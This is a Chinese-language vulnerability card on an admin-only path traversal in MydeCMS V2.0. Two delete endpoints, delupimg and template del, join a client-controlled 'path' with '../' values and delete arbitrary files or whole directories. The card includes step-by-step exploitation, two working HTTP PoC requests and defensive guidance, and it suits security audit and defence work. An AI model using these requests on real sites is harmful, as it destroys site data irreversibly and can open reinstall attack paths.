---
id: web-generic-file-inclusion-mydecms-delete-path-ids-traversal
title: MydeCMS 后台附件与模板删除接口 path 参数可控：ids 逗号列表与 id[] 数组拼接导致任意文件与目录删除
type: scenario
domain: web
path: web/generic/file-inclusion
technique: mydecms-delete-path-ids-traversal
aliases:
- MydeCMS 任意文件删除
- delupimg 路径穿越
- id[]=../s.txt
- delDirAndFile 递归删除
- 附件管理删除穿越
tags:
- php
- path-traversal
- arbitrary-file-delete
- arbitrary-directory-delete
- mydecms
- cms
- backend
- unlink
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V841
  verified_at: '2026-11-16T03:22:13+08:00'
  notes: 已对照原文与图11-20核对：页面页脚 Powered by MydeCms V2.0；delupimg 对 ids 去首尾逗号后 explode(',')，逐项 file_exists($this->pagebls['path'].$v) 后 unlink（图14），实测请求 path=..%2Fupfile%2F、ids=,../s.txt,（图12/15）；template del 对 id[] 数组拼 $this->pagebls['path'].trim 后 unlink 或 delDirAndFile（图18），两个构造函数均从 $_GET['path'] 取基目录（图13/19），实测请求 path=..%2Fview%2Fgreen%2F、id[]=../s.txt（图17/20）。核对时已把模板删除 PoC 的 path 由 ../view/ 修正为原文截图中的 ../view/green/。dedup 对 lmxcms fid[] 删除卡为 likely_duplicate，但产品、参数形态与递归删除 sink 均不同，按 --force 保留。原文未标注受影响版本，未设置 affected_versions。
---

## 一句话结论

MydeCMS 后台两个删除接口都把「GET 传入的目录参数 path」与「POST 传入的待删项」直接拼接后交给 `unlink()`/`delDirAndFile()`：附件管理的 `delupimg` 把 `ids` 按逗号拆成列表、模板管理的 `del` 接收 `id[]` 数组，两处都能在待删项里写 `../` 穿越出预期目录，删除任意文件；对目录路径则递归删除整个目录。

## 原理

- **目录参数同样可控**：两个控制器的构造函数都执行 `$this->pagebls['path'] = isset($_GET['path']) ? $_GET['path'] : null`，把 GET 的 `path` 原样作为删除基目录；它并没有被校验为某个固定附件/模板目录。
- **附件删除 delupimg**：`$ids = $_POST['ids']`，去掉首尾逗号后 `explode(",", $ids)`，对每个元素 `trim` 后执行 `if (file_exists($this->pagebls['path'] . $v)) unlink($this->pagebls['path'] . $v);`。待删项 `$v` 未被限制为文件名，`../s.txt` 会与可控的 `path` 拼接后穿越到目标文件。
- **模板删除 del**：`$idd = $_POST['id']`，若为数组则逐个 `trim`，拼成 `$filename = $this->pagebls['path'] . trim($idd[$i])`；`file_exists` 后，文件则 `unlink`，目录则 `mydecmsfun::delDirAndFile($filename)` 递归删除。数组元素同样可写 `../`。
- **为什么成立**：删除功能把「哪个目录下的哪个文件」完全交给客户端两个参数组合，没有 `basename`、`realpath` 或目录前缀校验；`unlink`/递归删除在文件系统解析 `..` 时已离开预期目录。
- **危害**：可删除配置文件、安装锁、模板、上传文件、其它应用数据，导致站点异常或被迫重装；删除安装锁可能触发重装流程，带来新的攻击面。删除操作不可逆。

## 触发条件

- 已取得后台管理员会话（附件管理/模板管理菜单）。
- 目标版本两个删除接口的 `path` GET 参数可控、`ids`/`id[]` 未过滤 `..`（原文测试环境页脚显示 MydeCms V2.0）。
- Web 进程对目标文件/目录有删除权限；目标存在。

## 利用步骤

1. 登录后台进入「附件管理 → 图片管理」，删除一张图片并抓包，得到 `control=upfile&action=delupimg` 请求，确认 GET 的 `path` 与 POST 的 `ids` 两个参数。
2. 在可恢复环境创建测试文件 `s.txt`，把 `ids` 改为 `,../s.txt,` 形式（保留首尾逗号匹配解析逻辑），发送后确认文件被删除。
3. 调整 `path` 与 `ids` 中 `../` 的层级，指向配置文件、安装锁或目标目录。
4. 进入「模板管理」，删除一个模板文件抓包，得到 `control=template&action=del` 请求；把 `id[]` 改为 `../s.txt` 发送，确认删除成功（原文实测请求返回操作完毕）。
5. 对目录路径传入 `id[]=../目标目录` 可触发 `delDirAndFile` 递归删除；操作前确认路径避免不可恢复损失。

## PoC

附件管理删除（`ids` 逗号列表 + 可控 `path`）：

```http
POST /admincms/index.php?control=upfile&action=delupimg&type=1&path=..%2Fupfile%2F HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin session>

ids=,../s.txt,
```

模板管理删除（`id[]` 数组 + 可控 `path`）：

```http
POST /admincms/index.php?control=template&action=del&type=0&path=..%2Fview%2Fgreen%2F HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin session>

id[]=../s.txt
```

成功时返回「操作完毕」类提示；原文模板删除实测 `path=../view/green/`（GET path 本身可控，可按目标部署目录调整层数）。

## 变体与关联

- 同类后台删除接口：[[web-generic-file-inclusion-clearcache-array-item-traversal-deldir]]（数组元素拼 runtime 后递归删除）、[[web-generic-file-inclusion-lmxcms-file-delete-fid-path-unlink]]（记录 id 与路径用分隔符拼接后 unlink）、[[web-generic-file-inclusion-goldlib-file-controller-delete-traversal]]。
- 若删除项被 `basename()` 处理，可尝试从可控的 `path` 参数本身做穿越（本卡两处都满足）。

## 检测与防御

- **目录固定**：删除接口的基目录必须服务端写死（附件目录/模板目录常量），禁止从请求参数读取 `path`。
- **文件名校验**：待删项只接受 `basename()` 后的文件名并校验存在映射记录；拒绝 `..`、绝对路径、分隔符。
- **权限与审计**：删除操作记录操作者、目标路径并支持回收站；后台管理账号最小权限。
- **检测**：请求的 `path` 参数或 `ids`/`id[]` 值含 `../`、`..%2f` 时告警；监控附件/模板目录外文件的删除行为与安装锁缺失。
